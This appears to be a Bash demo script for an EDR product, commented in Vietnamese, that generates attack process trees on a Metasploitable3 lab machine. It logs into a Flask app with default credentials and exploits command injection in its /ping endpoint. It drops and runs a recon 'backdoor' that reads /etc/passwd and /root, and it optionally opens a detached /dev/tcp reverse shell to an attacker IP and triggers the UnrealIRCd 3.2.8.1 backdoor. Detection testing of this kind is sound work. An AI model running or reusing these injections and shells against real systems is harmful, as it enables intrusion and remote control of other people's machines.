#!/usr/bin/env bash
# ==============================================================================
# LARP EDR — sinh cây tiến trình tấn công THẬT (chạy TRÊN máy nạn nhân).
#
# Kịch bản này chạy ngay trên Metasploitable3 (máy bạn toàn quyền làm chủ) và
# "tiêm" vào TIẾN TRÌNH WEB THẬT đang chạy: nó gọi lỗ hổng chèn lệnh ở /ping của
# ứng dụng Flask qua localhost, khiến CHÍNH tiến trình web (Flask) sinh ra chuỗi
# tiến trình độc hại:  flask → sh → python3 backdoor.py → bash → (id, whoami,
# uname, hostname, …).  Agent LARP EDR chụp được cây này và Detection Engine gắn
# cờ (web_spawned_shell, uploaded_file_execution, …) → hiện lên tab Cây tiến trình.
#
#   sudo bash scripts/victim_demo_spawn.sh                 # chuỗi web (mặc định)
#   ATTACKER=192.168.0.128 sudo bash scripts/victim_demo_spawn.sh   # + reverse shell
#   DO_IRCD=1 sudo bash scripts/victim_demo_spawn.sh       # + chuỗi UnrealIRCd (KB2)
#   HOLD=120 sudo bash scripts/victim_demo_spawn.sh        # giữ chuỗi sống 120s
#
# Đây là LAB của bạn, kiểm thử được phép. Chuỗi chỉ chạy recon vô hại rồi tự thoát.
# ==============================================================================
set -u

TARGET="${TARGET:-127.0.0.1}"          # web app chạy NGAY trên máy này
WEB_PORT="${WEB_PORT:-5000}"           # cổng Flask (demo_committee dùng 5000)
WEB_USER="${WEB_USER:-admin}"
WEB_PASS="${WEB_PASS:-admin123}"
ATTACKER="${ATTACKER:-}"               # tùy chọn: IP máy tấn công để bắn reverse shell
RS_PORT="${RS_PORT:-4444}"
HOLD="${HOLD:-90}"                     # giây giữ chuỗi sống để Agent kịp chụp snapshot
DO_IRCD="${DO_IRCD:-0}"                # 1 = kích hoạt thêm chuỗi UnrealIRCd backdoor
IRC_PORT="${IRC_PORT:-6667}"
UPLOAD_DIR="${UPLOAD_DIR:-/tmp/uploads}"
BACKDOOR="$UPLOAD_DIR/backdoor.py"

c_t=$'\033[1;36m'; c_c=$'\033[1;33m'; c_e=$'\033[1;32m'; c_w=$'\033[1;31m'; c_o=$'\033[0m'
say()  { printf '%s%s%s\n' "$c_t" "$*" "$c_o"; }
cmd()  { printf '%s  $ %s%s\n' "$c_c" "$*" "$c_o"; }
eye()  { printf '%s  → LARP EDR: %s%s\n' "$c_e" "$*" "$c_o"; }
warn() { printf '%s  !! %s%s\n' "$c_w" "$*" "$c_o"; }
have() { command -v "$1" >/dev/null 2>&1; }

have curl || { warn "thiếu curl — cài: sudo apt install curl"; exit 1; }
[[ $EUID -ne 0 ]] && warn "nên chạy bằng root (sudo) để chuỗi chạy với quyền root như một RCE thật."

COOKIE="$(mktemp /tmp/larp_vd_cookie.XXXX)"
RS_LOG="$(mktemp /tmp/larp_vd_rs.XXXX)"
cleanup() {
    rm -f "$COOKIE" "$RS_LOG" 2>/dev/null
    rm -f "$BACKDOOR" 2>/dev/null
}
trap cleanup EXIT

say "══════════════════════════════════════════════════════════════"
say "  LARP EDR — sinh cây tiến trình tấn công THẬT (máy nạn nhân)"
say "══════════════════════════════════════════════════════════════"
printf '  Web app   : http://%s:%s  (user %s)\n' "$TARGET" "$WEB_PORT" "$WEB_USER"
printf '  Giữ sống  : %ss   Reverse shell: %s   UnrealIRCd: %s\n' \
    "$HOLD" "${ATTACKER:-tắt}" "$([[ $DO_IRCD == 1 ]] && echo bật || echo tắt)"
echo

# --- 0. Kiểm tra web app có sống không ---------------------------------------
code="$(curl -s -o /dev/null -w '%{http_code}' --max-time 5 "http://$TARGET:$WEB_PORT/" 2>/dev/null)"
if [[ "$code" == "000" ]]; then
    warn "không kết nối được http://$TARGET:$WEB_PORT/ — ứng dụng web chưa chạy?"
    warn "Kiểm tra cổng web (WEB_PORT=...) hoặc khởi động lại app flask_web rồi chạy lại."
    exit 1
fi

# --- 1. Thả 'backdoor' đã upload (recon có kiểm soát, tự thoát) ---------------
mkdir -p "$UPLOAD_DIR"
cat > "$BACKDOOR" <<'PYEOF'
#!/usr/bin/env python3
# Backdoor demo CÓ KIỂM SOÁT cho LARP EDR: sinh một chuỗi tiến trình recon rõ
# ràng (id, whoami, uname, hostname, cat /etc/passwd) rồi giữ sống một lúc để
# Agent kịp chụp cây tiến trình, sau đó tự thoát. Không mở cổng, không phá gì.
import subprocess, time
HOLD = __HOLD__
sh = subprocess.Popen(["/bin/bash"], stdin=subprocess.PIPE)
recon = (
    "id\n"
    "whoami\n"
    "uname -a\n"
    "hostname\n"
    "cat /etc/passwd | head -n 3\n"
    "ls -la /root 2>/dev/null | head -n 3\n"
    "sleep " + str(HOLD) + "\n"
).encode()
try:
    sh.stdin.write(recon)
    sh.stdin.flush()
    sh.stdin.close()
except Exception:
    pass
time.sleep(HOLD + 5)
PYEOF
sed -i "s/__HOLD__/$HOLD/" "$BACKDOOR"
say "1) Đã thả backdoor: $BACKDOOR"
cmd "cat $BACKDOOR   # (recon có kiểm soát)"
echo

# --- 2. Đăng nhập web lấy cookie ---------------------------------------------
say "2) Đăng nhập web lấy cookie"
cmd "curl -c cookie -d 'username=$WEB_USER&password=$WEB_PASS' http://$TARGET:$WEB_PORT/login"
curl -s -c "$COOKIE" --max-time 8 \
    -d "username=$WEB_USER&password=$WEB_PASS" \
    "http://$TARGET:$WEB_PORT/login" >/dev/null
if [[ ! -s "$COOKIE" ]]; then
    warn "đăng nhập không trả cookie — kiểm tra WEB_USER/WEB_PASS. Vẫn thử tiếp (endpoint có thể không cần đăng nhập)."
fi
echo

inject() {  # inject "<lệnh chèn sau 127.0.0.1;>"
    curl -s -b "$COOKIE" --max-time 10 --get \
        --data-urlencode "ip=127.0.0.1;$1" \
        "http://$TARGET:$WEB_PORT/ping" >/dev/null 2>&1
}

# --- 3. Chứng minh RCE + quyền ----------------------------------------------
say "3) Chèn lệnh id; whoami; uname -a qua /ping (chứng minh RCE qua tiến trình web thật)"
cmd "curl -b cookie --get --data-urlencode 'ip=127.0.0.1;id;whoami;uname -a' http://$TARGET:$WEB_PORT/ping"
inject "id;whoami;uname -a"
sleep 1
echo

# --- 4. Chuỗi sâu: web → sh → python3 backdoor.py → bash → recon --------------
say "4) Kích hoạt chuỗi tiến trình sâu (web sinh shell → chạy backdoor → bash recon)"
cmd "curl -b cookie --get --data-urlencode 'ip=127.0.0.1;python3 $BACKDOOR' http://$TARGET:$WEB_PORT/ping"
inject "python3 $BACKDOOR"
eye "mở tab 'Cây tiến trình': flask → sh → python3 backdoor.py → bash → (id, whoami, uname…)."
eye "node độc hại hiện viền đỏ + badge cảnh báo; cạnh đỏ nối cha→con tới chúng."
echo

# --- 5. (tùy chọn) reverse shell ra máy tấn công -----------------------------
if [[ -n "$ATTACKER" ]]; then
    say "5) Bắn reverse shell ra $ATTACKER:$RS_PORT"
    warn "Ở MÁY TẤN CÔNG mở listener TƯƠNG TÁC trước (giữ foreground để gõ lệnh): nc -lvnp $RS_PORT"
    cmd "curl … 'ip=127.0.0.1;setsid bash -c \"bash -i >& /dev/tcp/$ATTACKER/$RS_PORT 0>&1\" &'"
    # setsid + & : tách khỏi tiến trình web nên shell SỐNG tiếp dù request HTTP đã kết thúc,
    # để hội đồng gõ whoami/id/ls trên listener mà không bị rớt.
    inject "setsid bash -c 'bash -i >& /dev/tcp/$ATTACKER/$RS_PORT 0>&1' &"
    eye "tab Diễn biến: giai đoạn 'Kết nối ra ngoài (điều khiển ngược)' tới $ATTACKER."
    eye "shell giữ kết nối trên listener — gõ whoami/id/ls để chứng minh, Ctrl+C để đóng."
    echo
fi

# --- 6. (tùy chọn) chuỗi UnrealIRCd backdoor (KB2) ---------------------------
if [[ "$DO_IRCD" == "1" ]]; then
    say "6) Kích hoạt UnrealIRCd 3.2.8.1 backdoor qua localhost:$IRC_PORT (ircd sinh shell)"
    irc_cmd="python3 $BACKDOOR"
    if have bash && exec 3<>"/dev/tcp/$TARGET/$IRC_PORT" 2>/dev/null; then
        printf 'AB;%s\n' "$irc_cmd" >&3
        sleep 2
        exec 3>&- 3<&- 2>/dev/null
        cmd "printf 'AB;$irc_cmd\\n' > /dev/tcp/$TARGET/$IRC_PORT"
        eye "rule 'Webshell Detection on Linux' (46d13066…) ghi hit từ shell do ircd sinh ra."
        eye "nếu rule đang 'active' → tạo sự cố; đang 'monitoring' → chỉ ghi lượt khớp giám sát."
    else
        warn "không kết nối được cổng IRC $IRC_PORT — bỏ qua chuỗi UnrealIRCd."
    fi
    echo
fi

# --- 7. Giữ sống cho Agent chụp rồi dọn --------------------------------------
say "7) Chuỗi đang chạy. Chờ ${HOLD}s để Agent gửi snapshot (xem Dashboard bây giờ)…"
eye "Process & Root Cause Analysis → chọn agent metasploitable3-ub1404 → tab All Processes."
if [[ -n "$ATTACKER" ]]; then
    for i in $(seq 1 "$HOLD"); do sleep 1; done
    printf '  --- nhật ký listener (nếu có) ở máy tấn công, không phải ở đây ---\n'
else
    for i in $(seq 1 "$HOLD"); do sleep 1; done
fi

say "Xong. Các tiến trình recon đã tự thoát; backdoor demo đã được xóa."
printf '  Muốn dọn tiến trình còn sót (nếu có): %spkill -f %s%s\n' "$c_c" "$BACKDOOR" "$c_o"
